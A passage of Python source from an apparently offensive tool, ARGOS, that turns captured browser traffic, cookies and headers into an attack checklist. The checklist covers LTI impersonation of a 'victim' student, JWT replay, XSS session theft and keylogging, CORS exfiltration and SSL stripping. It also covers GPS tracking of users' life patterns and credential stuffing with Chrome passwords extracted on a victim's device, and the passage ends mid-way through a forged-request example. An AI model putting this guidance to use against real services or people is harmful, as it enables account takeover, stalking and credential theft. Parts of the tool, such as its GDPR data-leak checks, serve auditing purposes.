            with open(path, "a", encoding="utf-8") as f:
                f.write(content)

    # Añadir al findings.json (atomic write: serializar antes de abrir el fichero)
    json_path = OUTPUT_DIR / "findings.json"
    if json_path.exists():
        try:
            with open(json_path, "r", encoding="utf-8") as f:
                data = json.load(f)
            data["attack_surface"] = vectors
            data["mfa_inference"] = {k: v for k, v in mfa_info.items()}
            data["jwt_analysis"] = jwt_analyses[:20]
            _serialized = json.dumps(data, ensure_ascii=False, indent=2, default=str)
            json_path.write_text(_serialized, encoding="utf-8")
            if session_dir:
                (session_dir / "findings.json").write_text(_serialized, encoding="utf-8")
        except Exception:
            pass


def generate_attack_checklist(findings, security_findings, storage_findings, pw_findings, session_dir=None):
    """Motor de dependencias para escenarios de ataque.

    Cada escenario entiende QUÉ dato necesita y QUÉ busca si lo encuentra.
    No lista datos aislados — cruza hallazgos por dominio para determinar viabilidad.

    Principios:
    - Los datos del objetivo (contraseña, email, DNI) NO son hallazgos de ataque
      — son ruido. Lo que importa es que la infraestructura LOS EXPONE.
    - ARGOS captura vía CDP, no vía MitM. Si un escenario requiere posición MitM
      (como SSL stripping), se indica explícitamente.
    - Cada escenario tiene DEPENDENCIAS: si encuentro X, busco Y en el MISMO dominio.
    """
    from collections import defaultdict
    lines = []
    w = lines.append

    # ── Filtrar FPs y datos propios ──
    # findings_real: sin FPs
    # findings_attack: solo datos expuestos por el servicio sobre OTROS usuarios
    findings_real   = [f for f in findings if not f.get("fp_suspect")]
    findings_attack = [f for f in findings_real if f.get("ownership") != "own"]

    # ── Pre-cálculo: reunir datos disponibles ──
    all_cookies = [f for f in storage_findings if f.get("type") == "cookie"]
    headers_by_domain = defaultdict(list)
    for sh in security_findings:
        surl = sh.get("url", "")
        try:
            sdomain = urlparse(surl).netloc
        except Exception:
            sdomain = ""
        if sdomain:
            headers_by_domain[sdomain].append(sh)

    cookies_by_domain = defaultdict(list)
    for c in all_cookies:
        cd = c.get("domain", "").lstrip(".")
        if cd:
            cookies_by_domain[cd].append(c)

    # Helper: dominio coincide (subdominio o exacto)
    def domain_match(d1, d2):
        if not d1 or not d2:
            return False
        return d1 == d2 or d1.endswith("." + d2) or d2.endswith("." + d1)

    # Helper: cookies de un dominio (con matching de subdominios)
    def cookies_for(domain):
        result = []
        for cd, ccs in cookies_by_domain.items():
            if domain_match(domain, cd):
                result.extend(ccs)
        return result

    # JWTs analizados (ya deduplicados)
    _, mfa_info, jwt_analyses = _build_attack_vectors(
        [f for f in findings if f.get("type") != "Cookie de sesión" and not f.get("fp_suspect")],
        security_findings, storage_findings, pw_findings
    )

    # ════════════════════════════════════════════════════════════════
    # ESCENARIO 1: Impersonación LTI sin autenticación real
    # DEPENDENCIA: JWT con claims LTI → buscar IsAuthenticated, deployment_id
    # ════════════════════════════════════════════════════════════════
    lti_jwts = [ja for ja in jwt_analyses if any(
        k.startswith("lti_") or k.startswith("nested_") for k in ja.get("claims", {}).keys()
    ) or any("IsAuthenticated" in issue or "AuthenticationType" in issue for issue in ja.get("auth_issues", []))]

    lti_auth_fail = [ja for ja in jwt_analyses if any(
        "IsAuthenticated=false" in issue or "UserId=0" in issue for issue in ja.get("auth_issues", [])
    )]

    lti_ott = [ja for ja in jwt_analyses if "lti_one_time_token" in ja.get("claims", {})]
    lti_deployment = any("lti_deployment_id" in ja.get("claims", {}) for ja in lti_jwts)
    lti_sourcedid = any("lti_person_sourcedid" in ja.get("claims", {}) for ja in lti_jwts)

    s1_deps = []
    if lti_jwts:
        s1_deps.append(("+", f"JWT con claims LTI detectado — {len(lti_jwts)} token(s)"))
        if lti_auth_fail:
            s1_deps.append(("+", f"IsAuthenticated=false / UserId=0 — {len(lti_auth_fail)} token(s) sin autenticacion real"))
            s1_deps.append(("→", "Si LTI no verifica identidad, buscar los parametros necesarios para forjar el request"))
            if lti_deployment:
                s1_deps.append(("+", "deployment_id expuesto — necesario para forjar el request LTI"))
            else:
                s1_deps.append(("-", "deployment_id NO detectado — necesario para impersonar, buscar en otros tokens"))
            if lti_sourcedid:
                s1_deps.append(("+", "person_sourcedid expuesto — identifica al estudiante en el LMS (dato structural, no personal)"))
            else:
                s1_deps.append(("-", "person_sourcedid NO detectado — buscar en claims LTI completos"))
        else:
            s1_deps.append(("-", "IsAuthenticated=false NO detectado — el sistema receptor SI verifica identidad"))
            s1_deps.append(("→", "Sin bypass de autenticacion, el vector LTI no es explotable directamente"))
    else:
        s1_deps.append(("-", "No se detectaron JWTs con claims LTI"))
        s1_deps.append(("→", "Sin trafico LTI, este escenario no aplica a esta sesion"))

    s1_viable = bool(lti_jwts) and bool(lti_auth_fail)

    # ════════════════════════════════════════════════════════════════
    # ESCENARIO 2: XSS → Robo de sesión (CSP ausente + cookie sin HttpOnly)
    # DEPENDENCIA: CSP ausente en dominio X → buscar cookies sin HttpOnly en X
    # ════════════════════════════════════════════════════════════════
    s2_deps = []
    xss_domains = []
    xss_keylog_domains = []  # CSP ausente + cookies auth CON HttpOnly (keylogging)
    for domain, sh_list in headers_by_domain.items():
        missing = {sh.get("header", "") for sh in sh_list if sh.get("type") == "missing_header"}
        weak = {sh.get("header", "") for sh in sh_list if sh.get("type") == "weak_header"}
        if "content-security-policy" not in missing and "content-security-policy" not in weak:
            continue
        domain_cookies = cookies_for(domain)
        session_no_httponly = [c for c in domain_cookies if c.get("cookie_criticality") == "CRITICO" and not c.get("httpOnly")]
        if session_no_httponly:
            xss_domains.append({
                "domain": domain,
                "cookies_no_httponly": len(session_no_httponly),
                "cookie_names": [c.get("label", "?")[:40] for c in session_no_httponly[:3]],
            })
        else:
            # CSP ausente pero cookies tienen HttpOnly — XSS puede hacer keylogging
            session_with_httponly = [c for c in domain_cookies if c.get("severity") == "own_session" and c.get("httpOnly")]
            if session_with_httponly:
                xss_keylog_domains.append({
                    "domain": domain,
                    "cookies_httponly": len(session_with_httponly),
                    "cookie_names": [c.get("label", "?")[:40] for c in session_with_httponly[:3]],
                })

    if xss_domains:
        s2_deps.append(("+", f"{len(xss_domains)} dominio(s) sin CSP con cookies de sesion sin HttpOnly"))
        for d in xss_domains:
            s2_deps.append(("→", f"{d['domain']}: {d['cookies_no_httponly']} cookie(s) vulnerable(s) — {', '.join(d['cookie_names'])}"))
        s2_deps.append(("→", "CSP ausente + cookie sin HttpOnly = XSS roba sesion via document.cookie"))
    if xss_keylog_domains:
        s2_deps.append(("+", f"{len(xss_keylog_domains)} dominio(s) sin CSP con cookies de sesion CON HttpOnly"))
        for d in xss_keylog_domains:
            s2_deps.append(("→", f"{d['domain']}: {d['cookies_httponly']} cookie(s) con HttpOnly — {', '.join(d['cookie_names'])}"))
        s2_deps.append(("→", "XSS no puede robar cookies con document.cookie, pero SI puede hacer keylogging e inyectar forms"))
    if not xss_domains and not xss_keylog_domains:
        domains_no_csp = []
        for domain, sh_list in headers_by_domain.items():
            missing = {sh.get("header", "") for sh in sh_list if sh.get("type") == "missing_header"}
            weak = {sh.get("header", "") for sh in sh_list if sh.get("type") == "weak_header"}
            if "content-security-policy" in missing or "content-security-policy" in weak:
                domains_no_csp.append(domain)
        if domains_no_csp:
            s2_deps.append(("+", f"{len(domains_no_csp)} dominio(s) sin CSP — pero sin cookies de sesion detectadas"))
            s2_deps.append(("-", "Sin cookies de sesion, XSS solo puede manipular la pagina (defacement, phishing in-page)"))
        else:
            s2_deps.append(("-", "CSP presente en todos los dominios con cookies — vector no aplicable"))

    s2_viable = bool(xss_domains)

    # ════════════════════════════════════════════════════════════════
    # ESCENARIO 3: Token LTI temporal reutilizable + replicación en subdominios
    # DEPENDENCIA: JWT LTI → buscar one_time_session_token
    #              Si token en N dominios → superficie N× mayor
    # ════════════════════════════════════════════════════════════════
    s3_deps = []
    replicated_jwts = [ja for ja in jwt_analyses if len(ja.get("domains", [])) > 1]

    if lti_ott:
        s3_deps.append(("+", f"one_time_session_token detectado en {len(lti_ott)} JWT(s) LTI"))
        s3_deps.append(("→", "El token es accesible en el trafico CDP — si se intercepta, se puede reutilizar"))
        for ja in lti_ott:
            exp = ja.get("exp_status", "")
            if exp:
                s3_deps.append(("→", f"Expiracion: {exp}"))
    elif lti_jwts:
        s3_deps.append(("-", "one_time_session_token NO detectado — buscar en claims completos del JWT"))
        s3_deps.append(("→", "Sin token temporal, la impersonacion LTI requiere forjar el request completo"))
    else:
        s3_deps.append(("-", "No se detectaron JWTs LTI — este escenario no aplica"))

    if replicated_jwts:
        total_domains = sum(len(ja.get("domains", [])) for ja in replicated_jwts)
        s3_deps.append(("+", f"{len(replicated_jwts)} token(s) replicados en {total_domains} dominios"))
        for ja in replicated_jwts[:3]:
            s3_deps.append(("→", f"{ja.get('algorithm', '?')} → {', '.join(ja.get('domains', [])[:3])}"))
        s3_deps.append(("→", "Un robo en CUALQUIERA de estos dominios compromete TODOS los demas"))
    else:
        if lti_jwts:
            s3_deps.append(("-", "Cada token aparece en un solo dominio — superficie de interceptacion normal"))

    s3_viable = bool(lti_ott) or bool(replicated_jwts)

    # ════════════════════════════════════════════════════════════════
    # ESCENARIO 4: HSTS ausente + cookies sin Secure (SSL stripping)
    # DEPENDENCIA: HSTS ausente en dominio X → buscar cookies sin Secure en X
    # NOTA: requiere posición MitM (Evilginx/PUCK), no ARGOS
    # ════════════════════════════════════════════════════════════════
    s4_deps = []
    hsts_domains = []
    for domain, sh_list in headers_by_domain.items():
        missing = {sh.get("header", "") for sh in sh_list if sh.get("type") == "missing_header"}
        if "strict-transport-security" not in missing:
            continue
        domain_cookies = cookies_for(domain)
        insecure_cookies = [c for c in domain_cookies if not c.get("secure")]
        if insecure_cookies:
            hsts_domains.append({
                "domain": domain,
                "cookies_no_secure": len(insecure_cookies),
                "cookie_names": [c.get("label", "?")[:40] for c in insecure_cookies[:3]],
            })

    if hsts_domains:
        s4_deps.append(("+", f"{len(hsts_domains)} dominio(s) sin HSTS con cookies sin Secure"))
        s4_deps.append(("→", "Sin HSTS, el navegador acepta downgrade HTTPS→HTTP (requiere posicion MitM con Evilginx/PUCK)"))
        for d in hsts_domains[:3]:
            s4_deps.append(("→", f"{d['domain']}: {d['cookies_no_secure']} cookie(s) sin Secure — {', '.join(d['cookie_names'])}"))
    else:
        domains_no_hsts = []
        for domain, sh_list in headers_by_domain.items():
            missing = {sh.get("header", "") for sh in sh_list if sh.get("type") == "missing_header"}
            if "strict-transport-security" in missing:
                domains_no_hsts.append(domain)
        if domains_no_hsts:
            s4_deps.append(("+", f"{len(domains_no_hsts)} dominio(s) sin HSTS — pero SIN cookies sin Secure"))
            s4_deps.append(("-", "Todas las cookies tienen flag Secure — SSL stripping no las captura"))
            s4_deps.append(("→", "Sin cookies sin Secure, el vector SSL stripping no aplica directamente"))
        else:
            s4_deps.append(("-", "HSTS presente en todos los dominios con cookies — vector no aplicable"))

    s4_viable = bool(hsts_domains)

    # ════════════════════════════════════════════════════════════════
    # ESCENARIO 5: Enumeración de infraestructura via headers y cookies
    # NO tiene dependencias de otros escenarios — siempre hay algo que enumerar
    # ════════════════════════════════════════════════════════════════
    s5_deps = []
    server_headers = set()
    for sh in security_findings:
        if sh.get("type") == "exposed_header":
            server_headers.add(f"{sh.get('header', '')}: {sh.get('value', '')[:60]}")

    cookie_tech = set()
    for c in all_cookies:
        name = c.get("label", "").lower()
        if "jsessionid" in name:
            cookie_tech.add("Java/Tomcat (JSESSIONID)")
        elif "bbsession" in name or "blackboard" in name:
            cookie_tech.add("Blackboard (BBSESSIONID)")
        elif "phpsessid" in name:
            cookie_tech.add("PHP (PHPSESSID)")
        elif "aspnet" in name:
            cookie_tech.add("ASP.NET (ASP.NET_SessionId)")

    tech_paths = set()
    for f in findings_real:
        url = f.get("url", "").lower()
        if "/webapps/" in url:
            tech_paths.add("Blackboard Learn (/webapps/)")
        elif "/api/v1/" in url or "/api/v2/" in url:
            tech_paths.add("REST API")
        elif ".php" in url:
            tech_paths.add("PHP")
        elif ".aspx" in url:
            tech_paths.add("ASP.NET")

    if server_headers:
        s5_deps.append(("+", f"{len(server_headers)} header(s) de servidor expuesto(s):"))
        for sh in sorted(server_headers)[:5]:
            s5_deps.append(("→", f"{sh}"))
    else:
        s5_deps.append(("-", "Headers de servidor no expuestos — buena configuracion"))

    if cookie_tech:
        s5_deps.append(("+", f"Cookies que revelan tecnologia: {', '.join(cookie_tech)}"))
        s5_deps.append(("→", "Un atacante busca CVEs para estas versiones exactas"))

    if tech_paths:
        s5_deps.append(("+", f"Rutas de API que revelan framework: {', '.join(tech_paths)}"))
        s5_deps.append(("→", "Las rutas permiten mapear endpoints y buscar vulnerabilidades especificas"))

    s5_viable = bool(server_headers) or bool(cookie_tech) or bool(tech_paths)

    # ════════════════════════════════════════════════════════════════
    # ESCENARIO 6: Exfiltración via CORS + credenciales
    # DEPENDENCIA: CORS permisivo → buscar cookies de sesión en el mismo dominio
    # ════════════════════════════════════════════════════════════════
    s6_deps = []
    cors_issues = []
    for sh in security_findings:
        if sh.get("header", "").lower() == "access-control-allow-origin":
            val = sh.get("value", "")
            if val == "*" or val == "null":
                cors_issues.append({"type": "wildcard", "domain": urlparse(sh.get("url", "")).netloc, "value": val})
            elif val and val not in ("", "none"):
                cors_issues.append({"type": "specific_origin", "domain": urlparse(sh.get("url", "")).netloc, "value": val})
            elif sh.get("type") == "cors_misconfiguration":
                # CORS reflection dinamica: el servidor refleja el Origin del request como ACAO + Allow-Credentials: true
                # No hay valor fijo en el finding porque la cabecera varia por request — igual de explotable que wildcard
                cors_issues.append({"type": "dynamic_reflection", "domain": urlparse(sh.get("url", "")).netloc, "label": sh.get("label", "CORS dinamico")})
        elif sh.get("header", "").lower() == "access-control-allow-credentials":
            val = sh.get("value", "").lower()
            if val == "true":
                cors_issues.append({"type": "credentials_true", "domain": urlparse(sh.get("url", "")).netloc})

    wildcard_cors = [c for c in cors_issues if c.get("type") == "wildcard"]
    specific_cors = [c for c in cors_issues if c.get("type") == "specific_origin"]
    creds_cors = [c for c in cors_issues if c.get("type") == "credentials_true"]
    dynamic_cors = [c for c in cors_issues if c.get("type") == "dynamic_reflection"]

    if wildcard_cors:
        s6_deps.append(("+", f"{len(wildcard_cors)} dominio(s) con Access-Control-Allow-Origin: *"))
        for c in wildcard_cors[:3]:
            s6_deps.append(("→", f"{c['domain']}"))
    else:
        s6_deps.append(("-", "No se detecto Access-Control-Allow-Origin: *"))

    if creds_cors:
        s6_deps.append(("+", f"{len(creds_cors)} dominio(s) con Access-Control-Allow-Credentials: true"))
        for c in creds_cors[:3]:
            domain_cookies = cookies_for(c["domain"])
            session_cookies = [cc for cc in domain_cookies if cc.get("cookie_criticality") == "CRITICO" or cc.get("severity") == "own_session"]
            if session_cookies:
                s6_deps.append(("→", f"{c['domain']}: {len(session_cookies)} cookie(s) de sesion — CORS + credenciales = exfiltracion directa"))
            else:
                s6_deps.append(("→", f"{c['domain']}: sin cookies de sesion detectadas en este dominio"))
    else:
        s6_deps.append(("-", "Access-Control-Allow-Credentials: true NO detectado"))

    if dynamic_cors:
        s6_deps.append(("+", f"{len(dynamic_cors)} dominio(s) con CORS reflection dinamico + credenciales [CRITICO]"))
        for c in dynamic_cors[:3]:
            domain_cookies = cookies_for(c["domain"])
            session_cookies = [cc for cc in domain_cookies if cc.get("cookie_criticality") == "CRITICO" or cc.get("severity") == "own_session"]
            if session_cookies:
                s6_deps.append(("→", f"{c['domain']}: refleja cualquier Origin + Allow-Credentials — {len(session_cookies)} cookie(s) de sesion = exfiltracion directa"))
            else:
                s6_deps.append(("→", f"{c['domain']}: refleja cualquier Origin + Allow-Credentials (sin cookies de sesion detectadas)"))
        s6_deps.append(("→", "Cualquier origen puede hacer fetch() autenticado a la API con las cookies de la victima — equivalente a wildcard"))

    if specific_cors:
        s6_deps.append(("+", f"{len(specific_cors)} dominio(s) con origen CORS especifico permitido"))
        s6_deps.append(("→", "Si el atacante controla un origen permitido, puede hacer fetch() con credenciales"))

    cors_exploit = bool(wildcard_cors) and bool(creds_cors)
    cors_origin = bool(specific_cors)
    s6_viable = cors_exploit or cors_origin or bool(dynamic_cors)

    # ════════════════════════════════════════════════════════════════
    # ESCENARIO 7: JWT/Bearer token replay — acceso autenticado sin credenciales
    # DEPENDENCIA: token capturado en tráfico → reusar antes de expiración
    # ════════════════════════════════════════════════════════════════
    s7_jwts = [f for f in findings_attack if "jwt" in f.get("type", "").lower()
               or "bearer" in f.get("type", "").lower()
               or "access_token" in f.get("type", "").lower()]
    s7_deps = []
    if s7_jwts:
        sample = s7_jwts[0]
        s7_deps.append(("+", f"{len(s7_jwts)} token(s) de autenticacion capturado(s) en trafico"))
        s7_deps.append(("→", f"Token: {sample.get('value','')[:60]}..."))
        s7_deps.append(("→", "Decodificar el JWT (base64 sin verificar): userId, roles, expiracion"))
        s7_deps.append(("→", "Reusar el token contra la API con curl/httpie antes de que expire"))
        s7_deps.append(("→", "Si no hay device binding: funciona desde cualquier IP/dispositivo"))
    else:
        s7_deps.append(("-", "No se capturaron JWT ni tokens de autenticacion en trafico"))
        s7_deps.append(("→", "Capturar en fase de login o al hacer peticiones autenticadas"))
    s7_viable = bool(s7_jwts)

    # ════════════════════════════════════════════════════════════════
    # ESCENARIO 8: Vigilancia de ubicacion GPS
    # DEPENDENCIA: coordenadas GPS en trafico → geolocalizar, doxxing, triangulacion
    # ════════════════════════════════════════════════════════════════
    s8_gps = [f for f in findings_attack if f.get("type") == "Ubicación precisa (GPS) a terceros"]
    s8_deps = []
    if s8_gps:
        # Construir pares de coordenadas (misma logica que generate_analysis)
        _s8_by_url = defaultdict(lambda: {"lats": [], "lons": []})
        for _gf in s8_gps:
            _v = _gf.get("value", "")
            _u = _gf.get("url", "")
            if '"lat"' in _v.lower():
                _s8_by_url[_u]["lats"].append(_v.split(":", 1)[-1].strip())
            else:
                _s8_by_url[_u]["lons"].append(_v.split(":", 1)[-1].strip())
        _s8_pairs = []
        _s8_seen = set()
        for _u, _c in _s8_by_url.items():
            for _i in range(min(len(_c["lats"]), len(_c["lons"]))):
                _p = f"{_c['lats'][_i]}, {_c['lons'][_i]}"
                if _p not in _s8_seen:
                    _s8_seen.add(_p)
                    _s8_pairs.append((_p, _u))

        # Detectar si las coordenadas estan agrupadas (reales) o dispersas (ofuscadas)
        _valid_lats, _valid_lons = [], []
        for _pair, _ in _s8_pairs:
            try:
                _la, _lo = _pair.split(",")
                _valid_lats.append(float(_la.strip()))
                _valid_lons.append(float(_lo.strip()))
            except Exception:
                pass
        _obfuscated = False
        if len(_valid_lats) >= 2:
            _lat_range = max(_valid_lats) - min(_valid_lats)
            _lon_range = max(_valid_lons) - min(_valid_lons)
            # Si el rango supera 5 grados en lat o 10 en lon, las coordenadas no son coherentes
            # con una sesion local — probablemente estan ofuscadas con ruido aleatorio por usuario
            _obfuscated = _lat_range > 5.0 or _lon_range > 10.0

        s8_deps.append(("+", f"{len(_s8_pairs)} coordenada(s) GPS capturada(s) en trafico"))
        for _pair, _url in _s8_pairs[:5]:
            endpoint = urlparse(_url).path[:50] if _url else "?"
            s8_deps.append(("→", f"{_pair}  [{endpoint}]"))
        if len(_s8_pairs) > 5:
            s8_deps.append(("→", f"... y {len(_s8_pairs) - 5} mas"))

        if _obfuscated:
            s8_deps.append(("-", f"Coordenadas DISPERSAS (rango lat={_lat_range:.1f} lon={_lon_range:.1f} grados) — la app aplica ruido aleatorio por usuario"))
            s8_deps.append(("-", "Los valores capturados no corresponden a ubicaciones reales — no son directamente utilizables"))
            s8_deps.append(("→", "Ataque de triangulacion activa posible pero requiere cuentas senuzlo en posiciones conocidas (fuera del alcance de ARGOS)"))
        else:
            s8_deps.append(("→", "Coordenadas agrupadas — corresponden a usuarios reales en la zona del objetivo"))
            s8_deps.append(("→", "Buscar en Google Maps / OpenStreetMap para identificar la zona exacta"))
            s8_deps.append(("→", "Si el endpoint expone coordenadas de OTROS usuarios: vigilancia masiva sin MitM"))
            s8_deps.append(("→", "Triangulacion: movimiento del objetivo a lo largo del tiempo → patrones de vida"))
    else:
        s8_deps.append(("-", "No se detectaron coordenadas GPS en trafico"))
        _obfuscated = False

    # viable solo si hay coordenadas Y no estan ofuscadas
    s8_viable = bool(s8_gps) and not _obfuscated

    # ════════════════════════════════════════════════════════════════
    # ESCENARIO 9: Datos sensibles (GDPR Art.9) enviados a adtech
    # DEPENDENCIA: GPS/VIH/orientacion en trafico + adtech SDK detectado
    # ════════════════════════════════════════════════════════════════
    s9_sensitive = [f for f in findings_attack if any(k in f.get("type", "").lower()
        for k in ("vih", "serolog", "hiv", "orientaci", "sexual", "etnia", "ethnicity", "gender", "gps", "ubicaci"))]
    s9_adtech = [f for f in findings_attack if "adtech" in f.get("type", "").lower()
                 or "tracker" in f.get("type", "").lower()]
    s9_deps = []
    if s9_sensitive and s9_adtech:
        adtech_names = list({f.get("value", "?") for f in s9_adtech})
        s9_deps.append(("+", f"{len(s9_sensitive)} dato(s) de categoria especial detectado(s) en trafico"))
        s9_deps.append(("+", f"Plataformas adtech detectadas: {', '.join(adtech_names[:5])}"))
        s9_deps.append(("→", "GDPR Art.9: datos de salud/orientacion sexual/etnia requieren consentimiento EXPLICITO"))
        s9_deps.append(("→", "Verificar si esos datos acompañan las llamadas al SDK de adtech (pcap + filtro)"))
        s9_deps.append(("→", "Si van juntos: denuncia ante autoridad de control (AEPD en España, ICO en UK)"))
        s9_deps.append(("→", "Evidencia: el pcap de ARGOS es admisible — muestra el trafico real enviado"))
    elif s9_sensitive:
        s9_deps.append(("+", f"{len(s9_sensitive)} dato(s) de categoria especial detectado(s) en trafico"))
        s9_deps.append(("-", "Sin adtech detectado — el envio a terceros no es verificable en esta sesion"))
        s9_deps.append(("→", "Capturar mas tiempo con proxy activo para ver a donde van estos datos"))
    elif s9_adtech:
        adtech_names = list({f.get("value", "?") for f in s9_adtech})
        s9_deps.append(("-", "Datos de categoria especial no detectados directamente"))
        s9_deps.append(("+", f"Adtech: {', '.join(adtech_names[:5])}"))
        s9_deps.append(("→", "Verificar que datos de usuario acompañan las llamadas SDK (puede haber PII no detectada)"))
    else:
        s9_deps.append(("-", "Sin datos sensibles Art.9 ni adtech detectados en esta sesion"))
    s9_viable = bool(s9_sensitive)

    # ════════════════════════════════════════════════════════════════
    # ESCENARIO 10: Credenciales guardadas en Chrome
    # DEPENDENCIA: ARGOS extrae Login Data de Chrome via DPAPI
    # ════════════════════════════════════════════════════════════════
    s10_deps = []
    chrome_count = len(pw_findings) if pw_findings else 0
    if pw_findings:
        sample_domains = list({urlparse(p.get("url","")).netloc for p in pw_findings if p.get("url")})[:5]
        s10_deps.append(("+", f"{chrome_count} credencial(es) de Chrome extraida(s)"))
        s10_deps.append(("→", f"Dominios: {', '.join(sample_domains)}"))
        s10_deps.append(("→", "Hacer credential stuffing: probar cada usuario/password en los servicios encontrados"))
        s10_deps.append(("→", "Buscar reutilizacion de contraseña entre servicios distintos"))
        s10_deps.append(("→", "Verificar si alguna credencial aplica a los dominios capturados en trafico"))
    else:
        s10_deps.append(("-", "No se extrajeron credenciales guardadas de Chrome"))
        s10_deps.append(("→", "ARGOS solo extrae passwords del perfil Chrome activo — no funciona en modo incognito"))
    s10_viable = bool(pw_findings)

    # ════════════════════════════════════════════════════════════════
    # ESCENARIO 11: Explotacion de perfil OSINT (datos de otros usuarios)
    # DEPENDENCIA: APIs que exponen datos de terceros (endpoints de discovery/feed)
    # ════════════════════════════════════════════════════════════════
    # Buscar endpoints que exponen datos de otros usuarios
    _exposed_urls = {f.get("url", "") for f in findings_attack if f.get("ownership") == "exposed"}
    _api_endpoints = {urlparse(u).path for u in _exposed_urls if u}
    s11_deps = []
    exposed_count = len(findings_attack)
    if exposed_count > 0:
        s11_deps.append(("+", f"{exposed_count} hallazgo(s) de datos de OTROS usuarios en el trafico"))
        if _api_endpoints:
            for ep in sorted(_api_endpoints)[:5]:
                s11_deps.append(("→", f"Endpoint: {ep}"))
        s11_deps.append(("→", "Estos datos son visibles sin posicion MitM — vienen del trafico normal del objetivo"))
        s11_deps.append(("→", "Repetir la peticion con el token JWT capturado para obtener datos frescos"))
        s11_deps.append(("→", "Combinar con GPS capturado para identificar usuarios por ubicacion"))
    else:
        s11_deps.append(("-", "No se detectaron datos de terceros expuestos en trafico"))
    s11_viable = exposed_count > 0

    # ════════════════════════════════════════════════════════════════
    # Escribir informe dedicado
    # ════════════════════════════════════════════════════════════════
    scenarios = [
        {
            "id": "1",
            "title": "Impersonacion LTI sin autenticacion real",
            "severity": "ALTO" if s1_viable else "INFO",
            "viable": s1_viable,
            "deps": s1_deps,
            "requires": "Conocer los parametros LTI (capturados por ARGOS en el trafico CDP)",
        },
        {
            "id": "2",
            "title": "XSS → robo de sesion (CSP ausente + cookie sin HttpOnly)",
            "severity": "ALTO" if s2_viable else "BAJO",
            "viable": s2_viable,
            "deps": s2_deps,
            "requires": "Vulnerabilidad XSS en el dominio (no detectada por ARGOS — requiere prueba manual)",
        },
        {
            "id": "3",
            "title": "Token LTI temporal reutilizable + replicacion en subdominios",
            "severity": "ALTO" if s3_viable else "INFO",
            "viable": s3_viable,
            "deps": s3_deps,
            "requires": "Interceptar el token LTI (via CDP proxy como ARGOS, o via XSS)",
        },
        {
            "id": "4",
            "title": "HSTS ausente + cookies sin Secure (SSL stripping)",
            "severity": "MEDIO" if s4_viable else "BAJO",
            "viable": s4_viable,
            "deps": s4_deps,
            "requires": "Posicion MitM (Evilginx/PUCK) — ARGOS detecta la condicion, no ejecuta el ataque",
        },
        {
            "id": "5",
            "title": "Enumeracion de infraestructura via headers y cookies",
            "severity": "MEDIO" if s5_viable else "BAJO",
            "viable": s5_viable,
            "deps": s5_deps,
            "requires": "Nada — los datos ya estan expuestos en el trafico capturado",
        },
        {
            "id": "6",
            "title": "Exfiltracion via CORS + credenciales",
            "severity": "ALTO" if cors_exploit else ("MEDIO" if cors_origin else "INFO"),
            "viable": s6_viable,
            "deps": s6_deps,
            "requires": "Que la victima visite una pagina controlada por el atacante",
        },
        {
            "id": "7",
            "title": "Replay de JWT/Bearer token — acceso autenticado sin credenciales",
            "severity": "ALTO" if s7_viable else "INFO",
            "viable": s7_viable,
            "deps": s7_deps,
            "requires": "Token capturado en trafico — reusar antes de que expire",
        },
        {
            "id": "8",
            "title": "Vigilancia de ubicacion GPS de usuarios",
            "severity": "ALTO" if s8_viable else "INFO",
            "viable": s8_viable,
            "deps": s8_deps,
            "requires": "Coordenadas GPS capturadas en trafico — no requiere posicion MitM",
        },
        {
            "id": "9",
            "title": "Datos GDPR Art.9 enviados a adtech (VIH, orientacion, GPS)",
            "severity": "CRITICO" if (s9_sensitive and s9_adtech) else ("ALTO" if s9_sensitive else "INFO"),
            "viable": s9_viable,
            "deps": s9_deps,
            "requires": "Datos capturados en trafico — evidencia directa de posible infraccion GDPR",
        },
        {
            "id": "10",
            "title": "Credenciales de Chrome — credential stuffing [SOLO EN DISPOSITIVO VICTIMA]",
            "severity": "CRITICO" if s10_viable else "INFO",
            "viable": False,   # No cuenta: datos del dispositivo local, no tráfico de red
            "local_device": True,
            "deps": s10_deps + [("→", "IMPORTANTE: solo relevante cuando ARGOS corre en el dispositivo de la victima, no en el propio")],
            "requires": "ARGOS corriendo en el dispositivo del objetivo con Chrome activo",
        },
        {
            "id": "11",
            "title": "OSINT de perfiles de otros usuarios via endpoints expuestos",
            "severity": "MEDIO" if s11_viable else "INFO",
            "viable": s11_viable,
            "deps": s11_deps,
            "requires": "Token JWT capturado + repetir peticion a los endpoints de discovery/feed",
        },
    ]

    w("=" * 70)
    w("ARGOS — CHECKLIST DE ESCENARIOS DE ATAQUE")
    w("=" * 70)
    w("")
    w("Cada escenario tiene DEPENDENCIAS: si encuentro X, busco Y en el mismo dominio.")
    w("Los datos del objetivo (contrasena, email, DNI) NO aparecen aqui —")
    w("lo que importa es que la infraestructura LOS EXPONE, no su contenido.")
    w("ARGOS captura via CDP. Cuando un escenario requiere posicion MitM (como")
    w("SSL stripping), se indica explicitamente — ARGOS detecta la condicion,")
    w("no ejecuta el ataque.")
    w("")

    # ── Recolectar datos para ejemplos de payload ──
    # Nombres de dominio reales para los ejemplos
    lti_domains = set()
    lti_endpoints = set()
    for ja in lti_jwts:
        for d in ja.get("domains", []):
            lti_domains.add(d)
        claims = ja.get("claims", {})
        if "lti_deployment_id" in claims:
            lti_endpoints.add(claims["lti_deployment_id"])

    cors_wildcard_domains = [c["domain"] for c in wildcard_cors] if wildcard_cors else []
    cors_origin_domains = [(c["domain"], c["value"]) for c in specific_cors] if specific_cors else []

    for s in scenarios:
        icon = "+" if s["viable"] else "-"
        w(f"  [{icon}] {s['id']}. {s['title']} [{s['severity']}]")
        w(f"      Requisito: {s['requires']}")
        w("")
        for dep_icon, dep_text in s["deps"]:
            w(f"      [{dep_icon}] {dep_text}")

        # ── Ejemplo de payload para cada escenario ──
        if s["id"] == "1" and s1_viable:
            # LTI bypass: forjar request POST
            domain = list(lti_domains)[:1] if lti_domains else ["<dominio_LTI>"]
            deployment = list(lti_endpoints)[:1] if lti_endpoints else ["<deployment_id>"]
            w("")
            w("      ╔══════════════════════════════════════════════════════════════╗")
            w("      ║  EJEMPLO DE ATAQUE — Impersonacion LTI                    ║")
            w("      ╠══════════════════════════════════════════════════════════════╣")
            w("      ║                                                              ║")
            w("      ║  1. ARGOS capturo el POST de lanzamiento LTI en             ║")
            w(f"      ║     {domain[0][:50]:<50s}║")
            w("      ║                                                              ║")
            w("      ║  2. Extraer del JWT los parametros:                         ║")
            w("      ║     - oauth_consumer_key: <del JWT capturado>                ║")
            w(f"      ║     - deployment_id: {deployment[0][:42]:<42s}║")
            w("      ║     - resource_link_id: <del JWT capturado>                ║")
            w("      ║     - lis_person_sourcedid: <del JWT capturado>            ║")
            w("      ║       ↑ Cambiar por el ID del estudiante victima            ║")
